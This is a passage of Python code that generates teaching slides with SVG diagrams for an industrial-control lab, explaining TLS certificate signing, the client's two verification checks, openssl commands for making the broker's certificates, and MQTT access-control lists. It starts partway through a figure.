<path d="M45 40 H183 L205 62 V230 H45 Z" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.6" stroke-dasharray="8 6" stroke-linejoin="round"/><path d="M183 40 V62 H205" fill="none" stroke="#1A1A1A" stroke-width="2" stroke-dasharray="6 5" stroke-linejoin="round"/><text x="57" y="80" font-family="Plex Mono,monospace" font-size="12.5" font-weight="700" fill="#1A1A1A">CN = ics-broker</text><text x="57" y="102" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">public key</text><text x="57" y="124" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">MIIBIjANBg&#8230;</text><text x="57" y="146" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">valid 2026&#8211;2036</text><text x="57" y="168" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">issuer:</text><text x="57" y="190" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">IBIS-Lab-CA</text>
<text x="125" y="262" text-anchor="middle" font-size="16" font-weight="700" fill="#1A1A1A">1 &#183; broker&rsquo;s details</text>
<line x1="215" y1="135" x2="293" y2="135" stroke="#1A1A1A" stroke-width="2.6" marker-end="url(#cak)"/><text x="254.0" y="125" text-anchor="middle" font-size="15" font-weight="700" fill="#1A1A1A">hash</text><text x="254.0" y="155" text-anchor="middle" font-size="13" fill="#6b675c">SHA-256</text>
<rect x="300" y="105" width="160" height="60" rx="8" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.6"/>
<text x="380" y="132" text-anchor="middle" font-family="Plex Mono,monospace" font-size="15" font-weight="700" fill="#1A1A1A">fingerprint</text>
<text x="380" y="153" text-anchor="middle" font-size="13" fill="#6b675c">32 bytes</text>
<text x="380" y="262" text-anchor="middle" font-size="16" font-weight="700" fill="#1A1A1A">2 &#183; fingerprint</text>
<text x="545" y="44" text-anchor="middle" font-family="Plex Mono,monospace" font-size="15" font-weight="700" fill="#B3121B">ca.key</text>
<circle cx="530" cy="66" r="11" fill="none" stroke="#B3121B" stroke-width="3"/><line x1="541" y1="66" x2="566" y2="66" stroke="#B3121B" stroke-width="3" stroke-linecap="round"/><line x1="559" y1="66" x2="559" y2="75" stroke="#B3121B" stroke-width="3" stroke-linecap="round"/><line x1="566" y1="66" x2="566" y2="73" stroke="#B3121B" stroke-width="3" stroke-linecap="round"/>
<line x1="545" y1="86" x2="545" y2="120" stroke="#B3121B" stroke-width="2.2" stroke-dasharray="4 4"/>
<line x1="468" y1="135" x2="612" y2="135" stroke="#1A1A1A" stroke-width="2.6" marker-end="url(#cak)"/><text x="540.0" y="125" text-anchor="middle" font-size="15" font-weight="700" fill="#1A1A1A"></text>
<text x="545" y="160" text-anchor="middle" font-size="15" font-weight="700" fill="#1A1A1A">sign</text>
<circle cx="660" cy="118" r="30" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="4.5"/><circle cx="660" cy="118" r="16.5" fill="none" stroke="#0B6B2E" stroke-width="2.7"/><path d="M649.5 118 l7.5 7.5 l15.0 -18.0" fill="none" stroke="#0B6B2E" stroke-width="4.2" stroke-linecap="round" stroke-linejoin="round"/><polygon points="645.0,145.0 675.0,145.0 672.0,175.0 660,163.0 648.0,175.0" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="3.0" stroke-linejoin="round"/>
<text x="660" y="262" text-anchor="middle" font-size="16" font-weight="700" fill="#1A1A1A">3 &#183; CA signature</text>
<line x1="712" y1="135" x2="812" y2="135" stroke="#1A1A1A" stroke-width="2.6" marker-end="url(#cak)"/><text x="762.0" y="125" text-anchor="middle" font-size="15" font-weight="700" fill="#1A1A1A">attach</text>
<path d="M825 40 H963 L985 62 V230 H825 Z" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.6" stroke-linejoin="round"/><path d="M963 40 V62 H985" fill="none" stroke="#1A1A1A" stroke-width="2" stroke-linejoin="round"/><text x="837" y="80" font-family="Plex Mono,monospace" font-size="12.5" font-weight="700" fill="#1A1A1A">CN = ics-broker</text><text x="837" y="102" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">public key</text><text x="837" y="124" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">MIIBIjANBg&#8230;</text><text x="837" y="146" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">valid 2026&#8211;2036</text><text x="837" y="168" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">issuer:</text><text x="837" y="190" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">IBIS-Lab-CA</text><circle cx="956" cy="190" r="15" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="2.2"/><circle cx="956" cy="190" r="8.2" fill="none" stroke="#0B6B2E" stroke-width="1.4"/><path d="M950.8 190 l3.8 3.8 l7.5 -9.0" fill="none" stroke="#0B6B2E" stroke-width="2.1" stroke-linecap="round" stroke-linejoin="round"/><polygon points="948.5,203.5 963.5,203.5 962.0,218.5 956,212.5 950.0,218.5" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="1.5" stroke-linejoin="round"/>

<text x="905" y="262" text-anchor="middle" font-size="16" font-weight="700" fill="#1A1A1A">4 &#183; <tspan font-family="Plex Mono,monospace">server.crt</tspan></text>
</svg>'''
slide(f'''<h1>How the CA signs <span class="mono">server.crt</span>.</h1>
<p class="lead">The CA works like a <span class="hl">notary</span>. The broker brings its details, and the CA stamps them with its seal. Only the stamped document is a certificate.</p>
{CASIGN_FIG}
<p class="note" style="margin-top:36px"><span class="mono">server.crt</span> has two parts: the broker&rsquo;s details (with <span class="hl">its public key</span>) and the CA signature. There is no secret key in it.</p>
<p class="note">Anyone can check the seal with <span class="mono">ca.crt</span>, but only <span class="mono">ca.key</span> can make it.</p>
<p class="note"><span class="mono">server.crt</span> is an <span class="hl">X.509</span> certificate: the standard format for certificates, the same one every HTTPS website uses.</p>''',
ref="broker/certs/server.crt", page=12)

# ---- 12a1-check1 check 1: the CA signature on server.crt ----
CHECK1_FIG = '''<svg viewBox="0 0 1040 250" xmlns="http://www.w3.org/2000/svg" style="display:block;width:100%;max-width:1040px;height:auto;margin:24px auto 0" font-family="Plex Sans,Arial">
<defs><marker id="c1k" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="11" markerHeight="11" markerUnits="userSpaceOnUse" orient="auto"><path d="M0 1 L9 5 L0 9 Z" fill="#1A1A1A"/></marker></defs>
<path d="M30 14 H84 L100 30 V104 H30 Z" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.6" stroke-linejoin="round"/><path d="M84 14 V30 H100" fill="none" stroke="#1A1A1A" stroke-width="2" stroke-linejoin="round"/><line x1="41" y1="40" x2="86" y2="40" stroke="#b9b4a6" stroke-width="3" stroke-linecap="round"/><line x1="41" y1="53" x2="86" y2="53" stroke="#b9b4a6" stroke-width="3" stroke-linecap="round"/><line x1="41" y1="66" x2="86" y2="66" stroke="#b9b4a6" stroke-width="3" stroke-linecap="round"/><circle cx="92" cy="88" r="12" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="1.8"/><circle cx="92" cy="88" r="6.6" fill="none" stroke="#0B6B2E" stroke-width="1.1"/><path d="M87.8 88 l3.0 3.0 l6.0 -7.2" fill="none" stroke="#0B6B2E" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"/><polygon points="86.0,98.8 98.0,98.8 96.8,110.8 92,106.0 87.2,110.8" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="1.2" stroke-linejoin="round"/>
<text x="124" y="52" font-family="Plex Mono,monospace" font-size="19" font-weight="700" fill="#1A1A1A">server.crt</text>
<text x="124" y="78" font-size="15.5" fill="#6b675c">sent by the broker</text>
<path d="M30 146 H84 L100 162 V236 H30 Z" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.6" stroke-linejoin="round"/><path d="M84 146 V162 H100" fill="none" stroke="#1A1A1A" stroke-width="2" stroke-linejoin="round"/><line x1="41" y1="172" x2="86" y2="172" stroke="#b9b4a6" stroke-width="3" stroke-linecap="round"/><line x1="41" y1="185" x2="86" y2="185" stroke="#b9b4a6" stroke-width="3" stroke-linecap="round"/><line x1="41" y1="198" x2="86" y2="198" stroke="#b9b4a6" stroke-width="3" stroke-linecap="round"/><circle cx="65" cy="196" r="15" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="2.2"/><circle cx="65" cy="196" r="8.2" fill="none" stroke="#0B6B2E" stroke-width="1.4"/><path d="M59.8 196 l3.8 3.8 l7.5 -9.0" fill="none" stroke="#0B6B2E" stroke-width="2.1" stroke-linecap="round" stroke-linejoin="round"/><polygon points="57.5,209.5 72.5,209.5 71.0,224.5 65,218.5 59.0,224.5" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="1.5" stroke-linejoin="round"/>
<text x="124" y="184" font-family="Plex Mono,monospace" font-size="19" font-weight="700" fill="#1A1A1A">ca.crt</text>
<text x="124" y="210" font-size="15.5" fill="#6b675c">already on the client</text>
<line x1="300" y1="60" x2="550" y2="102" stroke="#1A1A1A" stroke-width="2.4" marker-end="url(#c1k)"/>
<text x="425" y="70" text-anchor="middle" font-size="14.5" fill="#1A1A1A" transform="rotate(9.5 425 70)">details + CA signature</text>
<line x1="300" y1="192" x2="550" y2="130" stroke="#1A1A1A" stroke-width="2.4" marker-end="url(#c1k)"/>
<text x="425" y="150" text-anchor="middle" font-size="14.5" fill="#1A1A1A" transform="rotate(-13.9 425 150)">CA public key</text>
<rect x="560" y="74" width="120" height="80" rx="6" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="3"/><polyline points="576,130 598,112 616,122 638,96 662,108" fill="none" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"/><line x1="620" y1="154" x2="620" y2="166" stroke="#1A1A1A" stroke-width="3"/><line x1="598" y1="168" x2="642" y2="168" stroke="#1A1A1A" stroke-width="3" stroke-linecap="round"/>
<text x="620" y="198" text-anchor="middle" font-size="17" font-weight="700" fill="#1A1A1A">client</text>
<text x="620" y="220" text-anchor="middle" font-size="15" fill="#1A1A1A">checks the CA signature</text>
<line x1="694" y1="114" x2="774" y2="114" stroke="#1A1A1A" stroke-width="2.4" marker-end="url(#c1k)"/>
<path d="M792 114 l9 10 l20 -24" fill="none" stroke="#1A1A1A" stroke-width="4" stroke-linecap="round" stroke-linejoin="round"/>
<rect x="832" y="98" width="98" height="34" rx="3" fill="#FFE066"/>
<text x="840" y="123" font-size="23" font-weight="700" fill="#1A1A1A">genuine</text>
</svg>'''
slide(f'''<h1>Check 1: is <span class="mono">server.crt</span> genuine?</h1>
<p class="lead">The client checks the <span class="hl">CA signature</span> in <span class="mono">server.crt</span> with the CA&rsquo;s public key from <span class="mono">ca.crt</span>.</p>
{CHECK1_FIG}
<p class="note" style="margin-top:22px">If anything in <span class="mono">server.crt</span> was changed, or another CA signed it, the check fails.</p>
<p class="note"><span class="bd">Why it is needed:</span> without it, an attacker could send a fake <span class="mono">server.crt</span> with <span class="hl">their own public key</span>, and the client would trust it. This check protects the certificate&rsquo;s <span class="hl">integrity</span>.</p>''',
ref="broker/certs/server.crt", page=12)

# ---- 12a1-brsign how the broker signs the connection ----
BRSIGN_FIG = '''<svg viewBox="0 0 1040 276" xmlns="http://www.w3.org/2000/svg" style="display:block;width:100%;max-width:1040px;height:auto;margin:8px auto 0" font-family="Plex Sans,Arial">
<defs><marker id="bsk" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="11" markerHeight="11" markerUnits="userSpaceOnUse" orient="auto"><path d="M0 1 L9 5 L0 9 Z" fill="#1A1A1A"/></marker></defs>
<path d="M45 40 H183 L205 62 V230 H45 Z" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.6" stroke-linejoin="round"/><path d="M183 40 V62 H205" fill="none" stroke="#1A1A1A" stroke-width="2" stroke-linejoin="round"/><text x="57" y="78" font-family="Plex Mono,monospace" font-size="12.5" font-weight="700" fill="#1A1A1A">client hello</text><text x="57" y="98" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">&#160;&#160;&#183; random no.</text><text x="57" y="118" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">&#160;&#160;&#183; key share</text><text x="57" y="144" font-family="Plex Mono,monospace" font-size="12.5" font-weight="700" fill="#1A1A1A">server hello</text><text x="57" y="164" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">&#160;&#160;&#183; key share</text><text x="57" y="190" font-family="Plex Mono,monospace" font-size="12.5" font-weight="700" fill="#1A1A1A">server.crt</text>
<text x="125" y="262" text-anchor="middle" font-size="16" font-weight="700" fill="#1A1A1A">1 &#183; this connection</text>
<line x1="215" y1="135" x2="293" y2="135" stroke="#1A1A1A" stroke-width="2.6" marker-end="url(#bsk)"/><text x="254.0" y="125" text-anchor="middle" font-size="15" font-weight="700" fill="#1A1A1A">hash</text>
<rect x="300" y="105" width="160" height="60" rx="8" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.6"/>
<text x="380" y="132" text-anchor="middle" font-family="Plex Mono,monospace" font-size="15" font-weight="700" fill="#1A1A1A">fingerprint</text>
<text x="380" y="153" text-anchor="middle" font-size="13" fill="#6b675c">new every time</text>
<text x="380" y="262" text-anchor="middle" font-size="16" font-weight="700" fill="#1A1A1A">2 &#183; fingerprint</text>
<text x="545" y="44" text-anchor="middle" font-family="Plex Mono,monospace" font-size="15" font-weight="700" fill="#B3121B">server.key</text>
<circle cx="530" cy="66" r="11" fill="none" stroke="#B3121B" stroke-width="3"/><line x1="541" y1="66" x2="566" y2="66" stroke="#B3121B" stroke-width="3" stroke-linecap="round"/><line x1="559" y1="66" x2="559" y2="75" stroke="#B3121B" stroke-width="3" stroke-linecap="round"/><line x1="566" y1="66" x2="566" y2="73" stroke="#B3121B" stroke-width="3" stroke-linecap="round"/>
<line x1="545" y1="86" x2="545" y2="120" stroke="#B3121B" stroke-width="2.2" stroke-dasharray="4 4"/>
<line x1="468" y1="135" x2="612" y2="135" stroke="#1A1A1A" stroke-width="2.6" marker-end="url(#bsk)"/>
<text x="545" y="160" text-anchor="middle" font-size="15" font-weight="700" fill="#1A1A1A">sign</text>
<circle cx="660" cy="118" r="30" fill="#FFE066" stroke="#1A1A1A" stroke-width="4.5"/><circle cx="660" cy="118" r="16.5" fill="none" stroke="#1A1A1A" stroke-width="2.7"/><path d="M649.5 118 l7.5 7.5 l15.0 -18.0" fill="none" stroke="#1A1A1A" stroke-width="4.2" stroke-linecap="round" stroke-linejoin="round"/><polygon points="645.0,145.0 675.0,145.0 672.0,175.0 660,163.0 648.0,175.0" fill="#FFE066" stroke="#1A1A1A" stroke-width="3.0" stroke-linejoin="round"/>
<text x="660" y="262" text-anchor="middle" font-size="16" font-weight="700" fill="#1A1A1A">3 &#183; broker signature</text>
<line x1="712" y1="135" x2="812" y2="135" stroke="#1A1A1A" stroke-width="2.6" marker-end="url(#bsk)"/><text x="762.0" y="125" text-anchor="middle" font-size="15" font-weight="700" fill="#1A1A1A">send</text>
<path d="M825 40 H963 L985 62 V230 H825 Z" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.6" stroke-linejoin="round"/><path d="M963 40 V62 H985" fill="none" stroke="#1A1A1A" stroke-width="2" stroke-linejoin="round"/><text x="837" y="80" font-family="Plex Mono,monospace" font-size="12.5" font-weight="700" fill="#1A1A1A">CertificateVerify</text><text x="837" y="102" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A"></text><text x="837" y="124" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">the broker&#8217;s</text><text x="837" y="146" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">signature</text>
<circle cx="905" cy="186" r="17" fill="#FFE066" stroke="#1A1A1A" stroke-width="2.5"/><circle cx="905" cy="186" r="9.3" fill="none" stroke="#1A1A1A" stroke-width="1.5"/><path d="M899.0 186 l4.2 4.2 l8.5 -10.2" fill="none" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"/><polygon points="896.5,201.3 913.5,201.3 911.8,218.3 905,211.5 898.2,218.3" fill="#FFE066" stroke="#1A1A1A" stroke-width="1.7" stroke-linejoin="round"/>
<text x="905" y="262" text-anchor="middle" font-size="16" font-weight="700" fill="#1A1A1A">4 &#183; to the client</text>
</svg>'''
slide(f'''<h1>How the broker signs the connection.</h1>
<p class="lead">Anyone can send a copy of <span class="mono">server.crt</span>. To prove it is the real one, the broker signs this connection with <span class="hl mono">server.key</span>, which only it has.</p>
{BRSIGN_FIG}
<p class="note" style="margin-top:30px">The client puts a <span class="hl">random number</span> in its hello, new for every connection. So each signature is new, and an old one cannot be reused.</p>
<p class="note">Only <span class="mono">server.key</span> can make this signature. The client checks it with the public key from <span class="mono">server.crt</span>.</p>''',
ref="broker/safe/mosquitto.conf", page=12)

# ---- 12a1-check2 check 2: the broker's own signature ----
CHECK2_FIG = '''<svg viewBox="0 0 1040 250" xmlns="http://www.w3.org/2000/svg" style="display:block;width:100%;max-width:1040px;height:auto;margin:24px auto 0" font-family="Plex Sans,Arial">
<defs><marker id="c2k" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="11" markerHeight="11" markerUnits="userSpaceOnUse" orient="auto"><path d="M0 1 L9 5 L0 9 Z" fill="#1A1A1A"/></marker></defs>
<rect x="24" y="26" width="80" height="30" rx="6" fill="#FFE066" stroke="#1A1A1A" stroke-width="2.6"/><circle cx="37" cy="41" r="3" fill="#1A1A1A"/><line x1="78" y1="34" x2="78" y2="48" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/><line x1="85" y1="34" x2="85" y2="48" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/><line x1="92" y1="34" x2="92" y2="48" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/><rect x="24" y="62" width="80" height="30" rx="6" fill="#FFE066" stroke="#1A1A1A" stroke-width="2.6"/><circle cx="37" cy="77" r="3" fill="#1A1A1A"/><line x1="78" y1="70" x2="78" y2="84" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/><line x1="85" y1="70" x2="85" y2="84" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/><line x1="92" y1="70" x2="92" y2="84" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/>
<text x="124" y="52" font-size="19" font-weight="700" fill="#1A1A1A">broker</text>
<text x="124" y="78" font-size="15.5" fill="#6b675c">signs with <tspan font-family="Plex Mono,monospace">server.key</tspan></text>
<path d="M30 146 H84 L100 162 V236 H30 Z" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.6" stroke-linejoin="round"/><path d="M84 146 V162 H100" fill="none" stroke="#1A1A1A" stroke-width="2" stroke-linejoin="round"/><line x1="41" y1="172" x2="86" y2="172" stroke="#b9b4a6" stroke-width="3" stroke-linecap="round"/><line x1="41" y1="185" x2="86" y2="185" stroke="#b9b4a6" stroke-width="3" stroke-linecap="round"/><line x1="41" y1="198" x2="86" y2="198" stroke="#b9b4a6" stroke-width="3" stroke-linecap="round"/><circle cx="92" cy="220" r="12" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="1.8"/><circle cx="92" cy="220" r="6.6" fill="none" stroke="#0B6B2E" stroke-width="1.1"/><path d="M87.8 220 l3.0 3.0 l6.0 -7.2" fill="none" stroke="#0B6B2E" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"/><polygon points="86.0,230.8 98.0,230.8 96.8,242.8 92,238.0 87.2,242.8" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="1.2" stroke-linejoin="round"/>
<text x="124" y="184" font-family="Plex Mono,monospace" font-size="19" font-weight="700" fill="#1A1A1A">server.crt</text>
<text x="124" y="210" font-size="15.5" fill="#6b675c">passed check 1</text>
<line x1="300" y1="60" x2="550" y2="102" stroke="#1A1A1A" stroke-width="2.4" marker-end="url(#c2k)"/>
<text x="425" y="70" text-anchor="middle" font-size="14.5" fill="#1A1A1A" transform="rotate(9.5 425 70)">its signature</text>
<line x1="300" y1="192" x2="550" y2="130" stroke="#1A1A1A" stroke-width="2.4" marker-end="url(#c2k)"/>
<text x="425" y="150" text-anchor="middle" font-size="14.5" fill="#1A1A1A" transform="rotate(-13.9 425 150)">broker public key</text>
<rect x="560" y="74" width="120" height="80" rx="6" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="3"/><polyline points="576,130 598,112 616,122 638,96 662,108" fill="none" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"/><line x1="620" y1="154" x2="620" y2="166" stroke="#1A1A1A" stroke-width="3"/><line x1="598" y1="168" x2="642" y2="168" stroke="#1A1A1A" stroke-width="3" stroke-linecap="round"/>
<text x="620" y="198" text-anchor="middle" font-size="17" font-weight="700" fill="#1A1A1A">client</text>
<text x="620" y="220" text-anchor="middle" font-size="15" fill="#1A1A1A">checks the signature</text>
<line x1="694" y1="114" x2="774" y2="114" stroke="#1A1A1A" stroke-width="2.4" marker-end="url(#c2k)"/>
<path d="M792 114 l9 10 l20 -24" fill="none" stroke="#1A1A1A" stroke-width="4" stroke-linecap="round" stroke-linejoin="round"/>
<rect x="832" y="98" width="140" height="34" rx="3" fill="#FFE066"/>
<text x="840" y="123" font-size="23" font-weight="700" fill="#1A1A1A">real broker</text>
</svg>'''
slide(f'''<h1>Check 2: is it really the broker?</h1>
<p class="lead">The client checks the broker&rsquo;s signature with the <span class="hl">public key</span> from <span class="mono">server.crt</span>.</p>
{CHECK2_FIG}
<p class="note" style="margin-top:22px">Without <span class="mono">server.key</span>, no one can make a signature that fits.</p>
<p class="note"><span class="bd">Why it is needed:</span> <span class="mono">server.crt</span> is public, so an attacker can send a real copy of it. Without this check, they could pose as the broker and receive the password. This check proves who the broker is: <span class="hl">authentication</span>.</p>''',
ref="app/mqtt_link.py", page=12)

# ---- 12a1-make make the certificates yourself ----
slide('''<h1>How <span class="mono">broker/certs/</span> is made.</h1>
<div class="box code sm" style="font-size:18px;line-height:1.5;padding:20px 26px;margin:6px 0 14px"><span class="mut"># 1 &#183; the CA: its key pair, and ca.crt signed by itself</span><br>openssl req -x509 -newkey rsa:2048 -nodes -days 3650 &#92;<br>&nbsp;&nbsp;&nbsp;&nbsp;-keyout ca.key -out ca.crt -subj "/CN=IBIS-Lab-CA"&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&#8594; <span class="hl">ca.key, ca.crt</span><br><br><span class="mut"># 2 &#183; the broker: its key pair, and a request for the CA (server.csr)</span><br>openssl req -newkey rsa:2048 -nodes &#92;<br>&nbsp;&nbsp;&nbsp;&nbsp;-keyout server.key -out server.csr -subj "/CN=ics-broker"&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&#8594; <span class="hl">server.key, server.csr</span><br><br><span class="mut"># 3 &#183; the CA signs the request with ca.key &#8594; server.crt</span><br>echo "subjectAltName=DNS:ics-broker,DNS:localhost,IP:127.0.0.1" &gt; san.ext<br>openssl x509 -req -in server.csr -CA ca.crt -CAkey ca.key &#92;<br>&nbsp;&nbsp;&nbsp;&nbsp;-CAcreateserial -days 3650 -extfile san.ext -out server.crt&nbsp;&nbsp;&nbsp;&nbsp;&#8594; <span class="hl mono">server.crt</span></div>
<p class="note" style="font-size:20px"><span class="mono">server.csr</span> is the broker&rsquo;s data and public key, waiting for the CA&rsquo;s signature.</p>''',
ref="broker/certs/", page=12)

# ---- 12a2 what is an ACL (for newcomers) ----
ACL_FIG = '''<svg viewBox="0 0 1040 330" xmlns="http://www.w3.org/2000/svg" style="display:block;width:100%;max-width:1040px;height:auto;margin:14px auto 0" font-family="Plex Sans,Arial">
<text x="540.0" y="34" text-anchor="middle" font-size="18" font-weight="700" fill="#1A1A1A">plant data</text>
<text x="540.0" y="60" text-anchor="middle" font-size="15" fill="#6b675c">tank levels, pumps, valves</text>
<text x="865.0" y="34" text-anchor="middle" font-size="18" font-weight="700" fill="#1A1A1A">commands</text>
<text x="865.0" y="60" text-anchor="middle" font-size="15" fill="#6b675c">open a valve, stop a pump</text>
<line x1="30" y1="78" x2="1010" y2="78" stroke="#1A1A1A" stroke-width="2"/>
<line x1="30" y1="162" x2="1010" y2="162" stroke="#c9c4b5" stroke-width="1.5"/>
<line x1="30" y1="246" x2="1010" y2="246" stroke="#1A1A1A" stroke-width="2"/>
<line x1="360" y1="78" x2="360" y2="246" stroke="#c9c4b5" stroke-width="1.5"/>
<line x1="720" y1="78" x2="720" y2="246" stroke="#c9c4b5" stroke-width="1.5"/>
<text x="44" y="118" font-size="21" font-weight="700" fill="#1A1A1A">plant</text>
<text x="44" y="144" font-family="Plex Mono,monospace" font-size="15" fill="#1A1A1A">simulator_user</text>
<rect x="503.0" y="96" width="74" height="30" rx="3" fill="#FFE066"/><text x="540.0" y="118" text-anchor="middle" font-family="Plex Mono,monospace" font-size="21" font-weight="700" fill="#1A1A1A">write</text><text x="540.0" y="146" text-anchor="middle" font-size="15" fill="#6b675c">sends its readings</text>
<text x="865.0" y="118" text-anchor="middle" font-family="Plex Mono,monospace" font-size="21" font-weight="700" fill="#1A1A1A">read</text><text x="865.0" y="146" text-anchor="middle" font-size="15" fill="#6b675c">gets the commands</text>
<text x="44" y="202" font-size="21" font-weight="700" fill="#1A1A1A">console</text>
<text x="44" y="228" font-family="Plex Mono,monospace" font-size="15" fill="#1A1A1A">scada_user</text>
<text x="540.0" y="202" text-anchor="middle" font-family="Plex Mono,monospace" font-size="21" font-weight="700" fill="#1A1A1A">read</text><text x="540.0" y="230" text-anchor="middle" font-size="15" fill="#6b675c">shows the readings</text>
<rect x="828.0" y="180" width="74" height="30" rx="3" fill="#FFE066"/><text x="865.0" y="202" text-anchor="middle" font-family="Plex Mono,monospace" font-size="21" font-weight="700" fill="#1A1A1A">write</text><text x="865.0" y="230" text-anchor="middle" font-size="15" fill="#6b675c">sends the commands</text>
<path d="M44 280 l16 16 M60 280 l-16 16" stroke="#B3121B" stroke-width="3.4" stroke-linecap="round"/>
<text x="74" y="294" font-size="17" fill="#1A1A1A">The attacker logs in as <tspan font-family="Plex Mono,monospace">simulator_user</tspan> and sends &#8220;open the valve&#8221;: <tspan fill="#B3121B" font-weight="700">refused</tspan>. That account may only <tspan font-family="Plex Mono,monospace" font-weight="700">read</tspan> commands.</text>
</svg>'''
slide(f'''<h1>And what is an ACL?</h1>
<p class="lead">An <span class="bd">access-control list</span> on the broker says, for each account, which topics it may <span class="mono">write</span> (publish to) and which it may <span class="mono">read</span> (subscribe to).</p>
{ACL_FIG}
<p class="note" style="margin-top:14px">Without an ACL, the vulnerable broker lets <span class="hl">every account read and write everything</span>. That is how the attacker opened the valve.</p>
<p class="note">In the ACL file, <span class="mono">#</span> means &ldquo;every topic below&rdquo;: <span class="mono">commands/#</span> is all the commands.</p>''',
ref="broker/acl", page=12)

# ---- 12b the safe stack, in one picture ----
SAFE_FIG = '''<svg viewBox="0 0 1040 340" xmlns="http://www.w3.org/2000/svg" style="width:100%;height:auto;margin:6px 0 2px" font-family="Plex Sans,Arial">
<defs><marker id="sah" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="8" markerHeight="8" markerUnits="userSpaceOnUse" orient="auto"><path d="M0 1 L9 5 L0 9 Z" fill="#1A1A1A"/></marker></defs>
<circle cx="108" cy="84" r="25" fill="#fff" stroke="#1A1A1A" stroke-width="3"/>
<circle cx="108" cy="84" r="16" fill="none" stroke="#1A1A1A" stroke-width="2"/>
<path d="M101 84 l5 5 l9 -12" fill="none" stroke="#0B6B2E" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"/>
<polygon points="99,104 117,104 113,126 108,118 103,126" fill="#fff" stroke="#1A1A1A" stroke-width="2.2" stroke-linejoin="round"/>
<text x="108" y="150" text-anchor="middle" font-weight="700" font-size="17" fill="#1A1A1A">Certificate Authority</text>
<text x="108" y="169" text-anchor="middle" font-family="Plex Mono,monospace" font-size="13" fill="#1A1A1A">ca.crt</text>
<line x1="138" y1="91" x2="442" y2="91" stroke="#1A1A1A" stroke-width="2.5" marker-end="url(#sah)"/>
<text x="292" y="80" text-anchor="middle" font-size="15" fill="#1A1A1A">signs the broker&rsquo;s certificate</text>
<rect x="452" y="74" width="96" height="34" rx="6" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/>
<circle cx="467" cy="91" r="3" fill="#1A1A1A"/>
<line x1="521" y1="82" x2="521" y2="100" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/>
<line x1="529" y1="82" x2="529" y2="100" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/>
<line x1="537" y1="82" x2="537" y2="100" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/>
<rect x="452" y="112" width="96" height="34" rx="6" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/>
<circle cx="467" cy="129" r="3" fill="#1A1A1A"/>
<line x1="521" y1="120" x2="521" y2="138" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/>
<line x1="529" y1="120" x2="529" y2="138" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/>
<line x1="537" y1="120" x2="537" y2="138" stroke="#1A1A1A" stroke-width="2.2" stroke-linecap="round"/>
<rect x="543" y="69" width="18" height="14" rx="3" fill="#0B6B2E"/>
<path d="M547 69 V64 a5 5 0 0 1 10 0 V69" fill="none" stroke="#0B6B2E" stroke-width="2.6"/>
<circle cx="552" cy="76" r="1.8" fill="#fff"/>
<text x="500" y="172" text-anchor="middle" font-weight="700" font-size="21" fill="#1A1A1A">broker</text>
<text x="500" y="192" text-anchor="middle" font-family="Plex Mono,monospace" font-size="14" fill="#1A1A1A">listener 8883 (TLS)</text>
